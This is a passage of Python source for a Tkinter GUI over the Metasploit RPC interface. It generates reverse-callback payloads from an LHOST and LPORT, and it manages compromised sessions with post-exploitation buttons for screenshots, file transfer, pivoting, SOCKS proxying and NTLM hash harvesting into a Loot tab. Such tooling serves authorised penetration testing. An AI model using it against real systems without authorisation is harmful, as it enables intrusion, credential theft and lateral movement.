        self.gen_format = tk.StringVar(value="exe")
        ttk.Combobox(
            tab, textvariable=self.gen_format, values=FORMATS, width=44, state="readonly"
        ).grid(row=3, column=1, sticky="w", pady=6)

        ttk.Label(tab, text="LHOST").grid(row=4, column=0, sticky="e", padx=(0, 12), pady=6)
        self.gen_lhost = tk.StringVar(value=local_ip())
        ttk.Combobox(
            tab, textvariable=self.gen_lhost, values=local_ips(), width=44
        ).grid(row=4, column=1, sticky="w", pady=6)

        ttk.Label(tab, text="LPORT").grid(row=5, column=0, sticky="e", padx=(0, 12), pady=6)
        self.gen_lport = tk.StringVar(value="4444")
        ttk.Entry(tab, textvariable=self.gen_lport, width=46).grid(row=5, column=1, sticky="w", pady=6)

        ttk.Button(
            tab, text="⬇  Generate & Save", style="Accent.TButton",
            command=self._generate_payload,
        ).grid(row=6, column=1, sticky="w", pady=(18, 6), ipady=3, ipadx=8)
        self.gen_status = ttk.Label(tab, text="", style="Muted.TLabel", wraplength=560, justify="left")
        self.gen_status.grid(row=7, column=0, columnspan=2, sticky="w", pady=(6, 0))

    def _generate_payload(self):
        try:
            port = parse_port(self.gen_lport.get())
        except ValueError as e:
            messagebox.showerror("Invalid LPORT", str(e))
            return
        lhost = self.gen_lhost.get().strip()
        if not lhost:
            messagebox.showerror("Missing LHOST", "Set LHOST (the callback address).")
            return
        name = self.gen_payload.get().strip()
        fmt = self.gen_format.get().strip()
        # Send only the options we need: the payload's full default set includes
        # non-scalar values (e.g. AutoLoadExtensions) that the RPC rejects.
        opts = {"LHOST": lhost, "LPORT": port, "Format": fmt}
        try:
            raw = self.client.call(MsfRpcMethod.ModuleExecute, ["payload", name, opts], True)
            data = decode(raw)[b"payload"]
        except Exception as e:
            messagebox.showerror("Generate failed", str(e))
            return
        ext = FORMAT_EXT.get(fmt, fmt)
        path = filedialog.asksaveasfilename(
            title="Save payload", defaultextension=f".{ext}", initialfile=f"payload.{ext}",
        )
        if not path:
            return
        try:
            if isinstance(data, str):
                with open(path, "w", encoding="utf-8", newline="") as f:
                    f.write(data)
            else:
                with open(path, "wb") as f:
                    f.write(bytes(data))
        except OSError as e:
            messagebox.showerror("Save failed", str(e))
            return
        self.gen_status.config(text=f"Saved {len(data)} bytes  →  {path}")

    # ---------- Sessions tab ----------
    def _build_sessions_tab(self):
        tab = ttk.Frame(self.nb, padding=10)
        self.nb.add(tab, text="  Sessions  ")
        self.sess_tree = ttk.Treeview(
            tab, columns=("id", "type", "info", "tunnel"), show="headings"
        )
        for col, txt, w in (
            ("id", "ID", 50), ("type", "Type", 110),
            ("info", "Info", 460), ("tunnel", "Tunnel", 200),
        ):
            self.sess_tree.heading(col, text=txt)
            self.sess_tree.column(col, width=w)
        self.sess_tree.pack(fill="both", expand=True)
        self.sess_tree.bind("<Double-1>", self._interact_session)
        self.sess_empty = ttk.Label(
            tab, text="No active sessions yet. Double-click a session to interact.",
            style="Muted.TLabel",
        )
        self.sess_empty.pack(pady=8)
        btns = ttk.Frame(tab)
        btns.pack(fill="x", pady=(8, 0))
        ttk.Button(
            btns, text="▶  Interact", style="Accent.TButton",
            command=self._interact_session,
        ).pack(side="left", ipadx=4)
        ttk.Button(btns, text="Refresh", command=self._refresh_sessions).pack(side="left", padx=8)
        ttk.Button(btns, text="Kill session", command=self._kill_session).pack(side="left")

    def _refresh_sessions(self):
        try:
            sessions = self.client.sessions.list
            self.sess_tree.delete(*self.sess_tree.get_children())
            for sid, info in sessions.items():
                self.sess_tree.insert(
                    "", "end", iid=sid,
                    values=(sid, info.get("type"), info.get("info"), info.get("tunnel_peer")),
                )
            self.sess_empty.pack_forget() if sessions else self.sess_empty.pack(pady=8)
            self._update_owned(sessions)
        except Exception:
            pass
        self.after(3000, self._refresh_sessions)

    def _update_owned(self, sessions):
        """Mark hosts with a live session as 'owned' on the Targets map and
        fire the attack animation the first time each one is pwned."""
        if not hasattr(self, "_hosts"):
            return
        for info in sessions.values():
            ip = info.get("session_host") or info.get("target_host") or ""
            if not ip:
                tp = info.get("tunnel_peer", "") or ""
                ip = tp.rsplit(":", 1)[0] if tp else ""
            if not ip:
                continue
            h = self._hosts.get(ip)
            if h is None:
                self._hosts[ip] = {"services": [], "os": "unknown", "owned": True,
                                   "vuln": False, "suggestions": []}
            elif h["owned"]:
                continue
            else:
                h["owned"] = True
            self._draw_targets()
            self._animate_attack(ip)

    def _kill_session(self):
        sel = self.sess_tree.focus()
        if not sel:
            return
        try:
            self.client.sessions.session(sel).stop()
        except Exception as e:
            messagebox.showerror("Error", str(e))
        self._refresh_sessions()

    def _interact_session(self, event=None):
        sel = self.sess_tree.focus()
        if not sel:
            return
        self._open_session_window(sel, self.sess_tree.item(sel, "values"))

    def _open_session_window(self, sid, info):
        """Armitage-style live interaction window. Works for both meterpreter
        and shell sessions (both expose .write/.read), same pattern as the
        Console tab: a reader thread feeds a queue, the UI thread drains it."""
        try:
            sess = self.client.sessions.session(sid)
        except Exception as e:
            messagebox.showerror("Error", str(e))
            return
        stype = info[1] if len(info) > 1 else ""
        target = info[2] if len(info) > 2 else ""
        prompt = "meterpreter >" if stype == "meterpreter" else "shell >"

        win = tk.Toplevel(self)
        win.title(f"Session {sid}  •  {stype}  •  {target}")
        win.geometry("880x560")
        out = scrolledtext.ScrolledText(
            win, state="disabled", bg="#0c0c0c", fg="#8fd98f",
            insertbackground="#8fd98f", font=self.f_mono, borderwidth=0,
            highlightthickness=0, padx=10, pady=8,
        )
        out.pack(fill="both", expand=True, padx=8, pady=8)
        row = ttk.Frame(win)
        row.pack(fill="x", padx=8, pady=(0, 8))
        ttk.Label(row, text=prompt, font=self.f_mono).pack(side="left", padx=(0, 6))
        entry = ttk.Entry(row, font=self.f_mono)
        entry.pack(side="left", fill="x", expand=True)
        entry.focus()

        q = queue.Queue()
        stop = threading.Event()

        def reader():
            while not stop.is_set():
                try:
                    data = sess.read()
                    if data:
                        q.put(data)
                except Exception as e:
                    q.put(f"\n[session closed: {e}]\n")
                    return
                time.sleep(0.4)

        def poll():
            if stop.is_set():
                return
            while not q.empty():
                out.configure(state="normal")
                out.insert("end", q.get_nowait())
                out.see("end")
                out.configure(state="disabled")
            win.after(200, poll)

        def run_cmd(cmd):
            cmd = cmd.strip()
            if not cmd:
                return
            out.configure(state="normal")
            out.insert("end", f"\n{prompt} {cmd}\n")
            out.see("end")
            out.configure(state="disabled")
            try:
                sess.write(cmd)
            except Exception as e:
                messagebox.showerror("Write failed", str(e))

        def send(event=None):
            run_cmd(entry.get())
            entry.delete(0, "end")

        def on_close():
            stop.set()
            win.destroy()

        entry.bind("<Return>", send)
        ttk.Button(row, text="Send", command=send).pack(side="left", padx=(8, 0))

        # Quick post-exploitation actions (Armitage-style), sent to the session.
        quick = QUICK_METERPRETER if stype == "meterpreter" else QUICK_SHELL
        bar = ttk.Frame(win)
        bar.pack(fill="x", padx=8, pady=(0, 6), before=row)
        for label, cmd in quick:
            ttk.Button(bar, text=label, command=lambda c=cmd: run_cmd(c)).pack(side="left", padx=(0, 4))

        # Extra post-exploitation actions (A4): files, screenshot, pivot, loot.
        extras = ttk.Frame(win)
        extras.pack(fill="x", padx=8, pady=(0, 6), before=row)
        if stype == "meterpreter":
            ttk.Button(extras, text="Screenshot",
                       command=lambda: run_cmd("screenshot")).pack(side="left", padx=(0, 4))
            ttk.Button(extras, text="Download…",
                       command=lambda: self._prompt_cmd(run_cmd, "download", "Remote file to download")).pack(side="left", padx=(0, 4))
            ttk.Button(extras, text="Upload…",
                       command=lambda: self._prompt_cmd(run_cmd, "upload", "local_path remote_path")).pack(side="left", padx=(0, 4))
            ttk.Button(extras, text="Autoroute…",
                       command=lambda: self._prompt_cmd(run_cmd, "run autoroute -s", "Subnet, e.g. 10.0.0.0/24")).pack(side="left", padx=(0, 4))
            ttk.Button(extras, text="SOCKS proxy",
                       command=self._start_socks).pack(side="left", padx=(0, 4))
        ttk.Button(extras, text="→ Loot",
                   command=lambda: self._harvest_loot(out)).pack(side="left", padx=(0, 4))
        win.protocol("WM_DELETE_WINDOW", on_close)
        threading.Thread(target=reader, daemon=True).start()
        win.after(200, poll)

    # ---------- Loot tab (A7: harvested credentials) ----------
    def _build_loot_tab(self):
        tab = ttk.Frame(self.nb, padding=10)
        self.nb.add(tab, text="  Loot  ")
        self.loot_tab = tab
        self.loot_tree = ttk.Treeview(tab, columns=("user", "rid", "ntlm"), show="headings")
        for col, txt, w in (("user", "User", 200), ("rid", "RID", 70), ("ntlm", "NTLM hash", 380)):
            self.loot_tree.heading(col, text=txt)
            self.loot_tree.column(col, width=w)
        self.loot_tree.pack(fill="both", expand=True)
        ttk.Label(
            tab, text="Credentials harvested from session hashdump output (→ Loot button in a session window).",
            style="Muted.TLabel",
        ).pack(anchor="w", pady=(6, 0))

    # ---------- Jobs tab ----------
    def _build_jobs_tab(self):
        tab = ttk.Frame(self.nb, padding=10)
        self.nb.add(tab, text="  Jobs  ")
        self.jobs_tab = tab
        self.job_tree = ttk.Treeview(tab, columns=("id", "name"), show="headings")
        self.job_tree.heading("id", text="ID")
        self.job_tree.heading("name", text="Job")
        self.job_tree.column("id", width=50)
        self.job_tree.column("name", width=620)
        self.job_tree.pack(fill="both", expand=True)
        self.job_empty = ttk.Label(tab, text="No background jobs.", style="Muted.TLabel")
        self.job_empty.pack(pady=8)
        btns = ttk.Frame(tab)
        btns.pack(fill="x", pady=(8, 0))
        ttk.Button(btns, text="Refresh", command=self._refresh_jobs).pack(side="left")
        ttk.Button(btns, text="Kill job", command=self._kill_job).pack(side="left", padx=8)

        ttk.Label(tab, text="History", style="Muted.TLabel").pack(anchor="w", pady=(12, 2))
        self.jobs_hist_tree = ttk.Treeview(
            tab, columns=("id", "module", "start", "end", "outcome"),
            show="headings", height=8,
        )
        for col, txt, w in (
            ("id", "ID", 50), ("module", "Job", 360), ("start", "Start", 90),
            ("end", "End", 90), ("outcome", "Outcome", 110),
        ):
            self.jobs_hist_tree.heading(col, text=txt)
            self.jobs_hist_tree.column(col, width=w)
        self.jobs_hist_tree.pack(fill="x", pady=(0, 4))

        self._prev_jobs = {}
        self._prev_sessions = []
        self._hist_row = {}   # job id -> history tree row iid

    def _refresh_jobs(self):
        try:
            jobs = {str(k): v for k, v in self.client.jobs.list.items()}
            try:
                sess_ids = list(self.client.sessions.list.keys())
            except Exception:
                sess_ids = self._prev_sessions

            self.job_tree.delete(*self.job_tree.get_children())
            for jid, name in jobs.items():
                self.job_tree.insert("", "end", iid=jid, values=(jid, name))
            self.job_empty.pack_forget() if jobs else self.job_empty.pack(pady=8)

            now = time.strftime("%H:%M:%S")
            for jid, name in jobs.items():
                if jid not in self._prev_jobs:
                    row = self.jobs_hist_tree.insert(
                        "", "end", values=(jid, name, now, "", "running"))
                    self._hist_row[jid] = row

            ended = diff_jobs(self._prev_jobs, jobs, self._prev_sessions, sess_ids)
            for jid, name, outcome in ended:
                row = self._hist_row.get(jid)
                if row is not None:
                    vals = list(self.jobs_hist_tree.item(row, "values"))
                    vals[3], vals[4] = now, outcome
                    self.jobs_hist_tree.item(row, values=vals)

            if ended and self.nb.select() != str(self.jobs_tab):
                self.nb.tab(self.jobs_tab, text="  Jobs ●  ")

            self._prev_jobs, self._prev_sessions = jobs, sess_ids
        except Exception:
            pass
        self.after(3000, self._refresh_jobs)

    def _kill_job(self):
        sel = self.job_tree.focus()
        if not sel:
            return
        try:
            self.client.jobs.stop(sel)
        except Exception as e:
            messagebox.showerror("Error", str(e))
        self._refresh_jobs()


if __name__ == "__main__":
    MsfGui().mainloop()
